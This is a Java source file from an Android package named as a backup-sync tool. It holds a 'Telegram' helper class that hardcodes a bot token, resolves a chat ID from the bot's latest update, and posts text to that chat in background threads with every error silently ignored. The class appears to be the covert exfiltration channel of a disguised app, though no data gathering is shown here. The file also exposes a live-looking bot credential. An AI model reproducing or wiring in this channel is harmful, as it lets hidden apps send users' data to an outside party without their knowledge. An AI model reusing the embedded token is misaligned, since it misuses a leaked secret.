// language: Java, file: Telegram.java
package com.sync.backup;

import android.content.Context;
import android.content.SharedPreferences;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.*;
import java.net.*;

public final class Telegram {
    static final String BOT_TOKEN = "8941835093:AAF_CpHOs6gLm7NQHC7J0eScNVz1LF1ow18";
    static final String PREFS = "backupsync";

    private Telegram() {}

    public static String getChatId(Context ctx) {
        SharedPreferences p = ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE);
        String id = p.getString("chatId", null);
        if (id == null || id.isEmpty()) {
            id = resolveChatId();
            if (id != null) p.edit().putString("chatId", id).apply();
        }
        return id;
    }

    public static String resolveChatId() {
        try {
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/getUpdates?offset=-1");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setConnectTimeout(15000);
            c.setReadTimeout(15000);
            if (c.getResponseCode() != 200) return null;
            BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
            br.close();
            JSONObject root = new JSONObject(sb.toString());
            JSONArray result = root.optJSONArray("result");
            if (result == null || result.length() == 0) return null;
            JSONObject last = result.getJSONObject(result.length() - 1);
            JSONObject msg = last.optJSONObject("message");
            if (msg == null) msg = last.optJSONObject("edited_message");
            if (msg == null) return null;
            JSONObject chat = msg.optJSONObject("chat");
            return chat != null ? chat.optString("id", null) : null;
        } catch (Exception e) {
            return null;
        }
    }

    public static void send(final Context ctx, final String text) {
        new Thread(() -> {
            try {
                String chatId = getChatId(ctx);
                if (chatId == null || chatId.isEmpty()) return;
                sendMessage(chatId, text);
            } catch (Exception ignored) {}
        }).start();
    }

    public static void sendMessage(String chatId, String text) {
        if (chatId == null || chatId.isEmpty()) return;
        try {
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            String body = "chat_id=" + URLEncoder.encode(chatId, "UTF-8")
                        + "&parse_mode=HTML"
                        + "&text=" + URLEncoder.encode(text, "UTF-8");
            c.getOutputStream().write(body.getBytes("UTF-8"));
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    public static String escape(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }
}
